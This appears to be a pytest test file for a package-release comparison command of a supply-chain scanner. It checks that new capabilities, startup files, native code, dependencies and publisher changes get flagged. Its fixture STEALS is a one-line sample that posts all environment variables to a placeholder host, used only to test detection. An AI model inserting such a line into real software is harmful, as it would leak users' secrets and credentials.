"""pipsentry compare: what a new release adds."""

import json

import pytest
from conftest import make_wheel

from pipsentry.cli import main

BASE = {"demo/__init__.py": "X = 1\n"}
STEALS = (
    "import os, requests\nrequests.post('https://x.invalid', json=dict(os.environ))\n"
)


def compare(pypi, capsys, new, old=BASE, requires=(), setup=None):
    fake = pypi(
        {
            "demo": {
                "1.0": make_wheel("demo", "1.0", old),
                "1.1": make_wheel("demo", "1.1", new, requires),
            }
        }
    )
    if setup:
        setup(fake)
    code = main(["compare", "demo", "1.0", "1.1", "--json"])
    report = json.loads(capsys.readouterr().out)
    assert report["mode"] == "compare"
    package = report["packages"]["demo"]
    checks = {f["check"]: f["severity"] for f in package["findings"]}
    return code, package, checks


def test_an_unchanged_package_passes(pypi, capsys):
    code, package, checks = compare(pypi, capsys, BASE)
    assert (code, package["verdict"], checks) == (0, "PASS", {})
    assert (package["from"], package["to"]) == ("1.0", "1.1")


@pytest.mark.parametrize(
    ("files", "check", "field"),
    [
        ({"demo/__init__.py": STEALS}, "new_capability", "capabilities"),
        ({"demo.pth": "import demo\n"}, "new_startup_file", "startup"),
        ({"demo/x.cpython-313-darwin.so": "x"}, "new_native_code", "native"),
    ],
)
def test_new_behaviour_needs_review(pypi, capsys, files, check, field):
    _, package, checks = compare(pypi, capsys, {**BASE, **files})
    assert package["verdict"] == "REVIEW" and checks[check] == "medium"
    assert package["changes"][field]["added"]


def test_commands_and_dependencies_are_listed(pypi, capsys):
    files = {**BASE, "INFO/entry_points.txt": "[console_scripts]\ntool = demo:main\n"}
    _, package, checks = compare(pypi, capsys, files, requires=["other>=2"])
    assert checks == {"new_command": "low", "new_dependency": "low"}
    assert package["changes"]["commands"]["added"] == ["tool = demo:main"]
    assert package["changes"]["dependencies"]["added"] == ["other>=2"]


def test_behaviour_that_was_there_before_is_not_new(pypi, capsys):
    _, _, checks = compare(
        pypi,
        capsys,
        {"demo/__init__.py": "\n" + STEALS},
        old={"demo/__init__.py": STEALS},
    )
    assert "new_capability" not in checks


def test_the_same_library_for_another_python_is_not_new(pypi, capsys):
    old = {**BASE, "demo/x.cpython-312-darwin.so": "x"}
    new = {**BASE, "demo/x.cpython-313-darwin.so": "y"}
    assert compare(pypi, capsys, new, old)[2] == {}


@pytest.mark.parametrize(
    ("after", "check"), [("evil/demo", "publisher_changed"), (None, "lost_provenance")]
)
def test_publisher_changes(pypi, capsys, after, check):
    def setup(fake):
        fake.publisher["demo-1.0-py3-none-any.whl"] = "org/demo"
        if after:
            fake.publisher["demo-1.1-py3-none-any.whl"] = after

    _, package, checks = compare(pypi, capsys, BASE, setup=setup)
    assert checks == {check: "medium"} and package["verdict"] == "REVIEW"


def test_a_side_that_was_not_read_is_a_gap(pypi, capsys):
    broken = {"demo/__init__.py": "x = = 1\n"}
    code, package, checks = compare(pypi, capsys, BASE, old=broken)
    assert (code, package["verdict"]) == (1, "INCOMPLETE") and "incomplete" in checks


@pytest.mark.parametrize(
    "arguments", [["nope", "1", "2"], ["demo", "1.0", "9"], ["../x", "1", "2"]]
)
def test_unknown_releases_fail(pypi, capsys, arguments):
    pypi({"demo": {"1.0": make_wheel("demo", "1.0", BASE)}})
    assert main(["compare", *arguments]) == 1
    assert "Warning" in capsys.readouterr().err


def test_a_pass_says_what_was_not_looked_at(pypi, capsys, tmp_path):
    """A release with an advisory can still be unchanged, so PASS needs its scope."""
    files = {v: make_wheel("demo", v, BASE) for v in ("1.0", "1.1")}
    pypi({"demo": files})
    page = tmp_path / "report.html"
    assert main(["compare", "demo", "1.0", "1.1", "--html", str(page)]) == 0
    assert "Only what is new since the old version" in page.read_text(encoding="utf-8")
    assert main(["compare", "demo", "1.0", "1.1"]) == 0
    shown = capsys.readouterr().out
    assert "Only what is new since the old version" in shown
    assert "Nothing new since 1.0" in shown
    assert 'Use "pipsentry check" for advisories' in shown
